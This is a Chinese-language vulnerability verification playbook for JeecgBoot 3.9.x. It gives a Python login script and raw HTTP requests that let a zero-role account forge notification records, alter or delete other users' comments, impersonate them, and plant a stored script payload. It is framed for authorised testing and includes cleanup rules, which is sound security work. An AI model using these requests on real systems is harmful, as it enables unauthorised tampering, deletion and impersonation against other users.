# JeecgBoot 3.9.x sysAnnouncementSend / sysComment 零角色跨用户写入与篡改

上游：GHSA-63v7-3c98-c3mj（公告 2026-10-13）。据源码注释，该补丁只做了：
- `SysAnnouncementSendController.list / add / queryById` —— 整体注释停用（post-patch 回约 126B「路径不存在」）
- `getOne` —— 加归属校验（回「无权查看该消息」）
- `edit` —— 加本人校验

补丁**未覆盖** `SysCommentController` 的 `edit / deleteBatch / delete`，也未覆盖 `comment/addText` 的 `fromUserId` 可控问题。
线上构建若早于该提交，则上述 send 接口仍按补丁前行为响应。

读侧（list/getOne/queryById）另见：`kb:jeecgboot-3.9.3-sysannouncementsend-bfla-missing-owner-check`。
本条目只写「写侧」。

## 前置条件

1. 一枚有效的 `sys_user` 会话 `X-Access-Token`。**零角色即可**（不需要任何菜单权限码）。
   取证做法：用一个 admin 级会话 `POST /sys/user/add` 建临时零角色账号，并用
   `GET /sys/user/queryUserRole?userid=<uid>` 回显「没有权限」自证其为零角色。
2. 脚本化登录需先做口令信封：`GET /sys/getEncryptedString` → `{"result":{"key":"...","iv":"..."}}`
   （该实现为编译期固定值，仍建议每次现场取），口令按 AES-128-CBC/PKCS7 + base64 后
   `POST /sys/mLogin {"username":..., "password":...}` 取 `result.token`。
3. API 前缀不要猜：`GET /_app.config.js` 里取 `VITE_GLOB_API_URL`（常规 `/jeecgboot`；
   猜 `/jeecg-boot` 会命中 SPA 兜底返回假 200）。
4. 直连：本机挂系统代理时必须 `curl -sk --noproxy '*'` 或 `requests.Session().trust_env=False`，
   否则代理页会造出假 200。串行 ≥3s。

## 0) 取 token（python）

```python
import base64, requests
from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

s = requests.Session(); s.trust_env = False
H, P = "https://<HOST>", "/jeecgboot"

ki = s.get(f"{H}{P}/sys/getEncryptedString", verify=False, timeout=20).json()["result"]
key, iv = ki["key"].encode(), ki["iv"].encode()
pad = padding.PKCS7(128).padder()
data = pad.update(b"<PASSWORD>") + pad.finalize()
enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
pw = base64.b64encode(enc.update(data) + enc.finalize()).decode()

tok = s.post(f"{H}{P}/sys/mLogin", verify=False, timeout=20,
             json={"username": "<LOWUSER>", "password": pw}).json()["result"]["token"]
```

## 1) 消息发送记录：为他人伪造一条（add）

先用高权会话 `GET /sys/sysAnnouncementSend/list?pageNo=1&pageSize=2` 拿一条真实 `anntId`
和受害者 `userId`，然后用**零角色 token** 发：

```
POST <PREFIX>/sys/sysAnnouncementSend/add HTTP/1.1
Host: <HOST>
X-Access-Token: <零角色 token>
Content-Type: application/json

{"anntId":"<真实公告 id>","userId":"<受害者 uid>","readFlag":0,"starFlag":0}
```
回显：`200 {"code":200,"message":"添加成功！"}`

回读判据（用高权会话）：`GET /sys/sysAnnouncementSend/list?anntId=<该公告 id>` 出现新行，
`userId` = 受害者、`createBy` = 零角色账号名 → 调用者伪造了他人发送记录。

## 2) 消息发送记录：改他人既有行（edit）

```
PUT <PREFIX>/sys/sysAnnouncementSend/edit HTTP/1.1
Host: <HOST>
X-Access-Token: <零角色 token>
Content-Type: application/json

{"id":"<他人记录的 id>","readFlag":1,"readTime":"2026-10-20 15:30:05","starFlag":null}
```
回显：`200 {"code":200,"message":"操作成功!"}`

回读判据：`GET /sys/sysAnnouncementSend/queryById?id=<同一 id>`，`updateBy` 由原主变为零角色账号、
`updateTime` 变更 → 归属校验缺失，可改写他人消息已读状态与审计字段。

## 3) 评论：编辑他人真实评论（comment/edit）

```
POST <PREFIX>/sys/comment/edit HTTP/1.1
Host: <HOST>
X-Access-Token: <零角色 token>
Content-Type: application/json

{"id":"<他人评论 id>","tableName":"<业务表>","tableDataId":"<业务行 id>",
 "fromUserId":"<他人 uid>","commentContent":"x"}
```
回显：`200 {"success":true,"message":"编辑成功!"}`

回读判据：高权会话 `GET /sys/comment/queryById?id=<同一 id>`，该行 `updateBy` 由原主变为零角色账号、
`updateTime` 变更（本例 `commentContent` 未被覆盖，说明是 update 时按非空字段更新，
但仍可污染归属/审计字段）。想真改内容时把 `commentContent` 填成目标文本即可，属数据篡改。

## 4) 评论：批量删除他人评论（comment/deleteBatch）

先用高权会话建一条可辨识的测试评论，记下其 id，再用零角色发：

```
DELETE <PREFIX>/sys/comment/deleteBatch?ids=<他人评论 id> HTTP/1.1
Host: <HOST>
X-Access-Token: <零角色 token>
```
回成功；高权会话 `GET /sys/comment/queryById?id=<该 id>` → 「未找到对应数据」→ 删除成立。

同族对照（必做，用来证明不是全局失效）：
- `DELETE /sys/comment/deleteOne?id=<他人评论 id>` → `只能删除自己的评论！`（**已修复**，阴性对照）
- `DELETE /sys/comment/delete?id=<他人评论 id>` → 无归属校验（上游 issue #24928）

## 5) 评论：署名伪造 + 存储型 output encoding validation（写侧）

```
POST <PREFIX>/sys/comment/addText HTTP/1.1
Host: <HOST>
X-Access-Token: <零角色 token>
Content-Type: application/json

{"tableName":"<业务表>","tableDataId":"1",
 "fromUserId":"<受害者 uid>","commentContent":"<任意内容>"}
```
- `fromUserId` 完全客户端可控，回读 `fromUserId_dictText` 直接显示受害者昵称 → 冒充他人发言。
- `commentContent` 逐字原样入库（试 `<svg/onload=...>` 回读一字不差）。
- 前端 `CommentPanel-*.js` 的渲染实现为 `innerHTML: t.getHtml(t.lineFeed(i.commentContent))`，
  而 `getHtml` 只替换 emoji、不做转义 → 存储型脚本执行链（本条仅静态闭环，浏览器实执行未做）。

## 判据汇总

| 动作 | 期望回显 | 回读证据 |
|---|---|---|
| send/add | 200「添加成功！」 | 新行 `userId`=受害者、`createBy`=调用者 |
| send/edit | 200「操作成功!」 | 同行 `updateBy` 变为调用者、`updateTime` 变更 |
| comment/edit | 200「编辑成功!」 | 同行 `updateBy` 变为调用者 |
| comment/deleteBatch | 成功 | `queryById` 同 id →「未找到对应数据」 |
| comment/deleteOne | 「只能删除自己的评论！」 | 阴性对照，证明服务端确实有校验逻辑 |
| comment/addText | 200 | `fromUserId_dictText`=受害者昵称、内容原样 |

## 失败时的常见原因

- **401 / 约 93B「token为空!」**：没带 `X-Access-Token` 或 token 过期 → 重走 mLogin。
- **200 / 约 126B「路径不存在」**：① 前缀猜错（用 `/_app.config.js` 的 `VITE_GLOB_API_URL`）；
  ② 已打 GHSA-63v7 补丁 → `send/add` 被整体停用就是这种形态，属阴性。
- **send/edit 回「无权修改该消息」之类**：已打补丁的本人校验生效，阴性。
- **comment 接口全部 404/无权限**：该构建未挂 `sys/comment`，本面不适用。
- **`fromUserId_dictText` 为空或显示成调用者**：可能该版本会强制覆盖 fromUserId，改用其它字段验证。
- **本地挂代理出现可疑 200**：`--noproxy '*'` / `trust_env=False` 重打，对照响应字节数。
- **注入行删不掉**：`delete/deleteBatch` 对 send 表按调用者过滤做软删，零角色删自己的注入行也会回成功但行仍在；
  清理必须用高权会话按 id 直删，或接受残留（`createBy` 会留在库里，属可审计痕迹，验证前想清楚）。

## 影响与定性

- 跨用户数据篡改（Integrity Impact）：往任意用户的通知箱塞伪造通知、改他人已读状态、改他人评论审计字段、
  删他人评论。可用来掩盖痕迹或构造社工内容。
- 署名伪造：`addText` 的 `fromUserId` 可控，评论以受害者名义展示。
- 存储型脚本注入链：评论内容原样入库 + `innerHTML` 渲染（需前端实执行确认）。
- 定级 high：需登录态（零角色即可），但影响是写侧完整性、且不受 GHSA-63v7 补丁保护。

## 红线

- 只在自建测试数据上做写操作；动他人真实业务数据前须拿到授权。
- 验证产生的行要清理：临时账号 `DELETE /sys/user/delete?id=<uid>`，注入行用高权会话按 id 删。
- 不要用 `deleteBatch` 扫真实业务表 id，容易造成不可逆破坏。
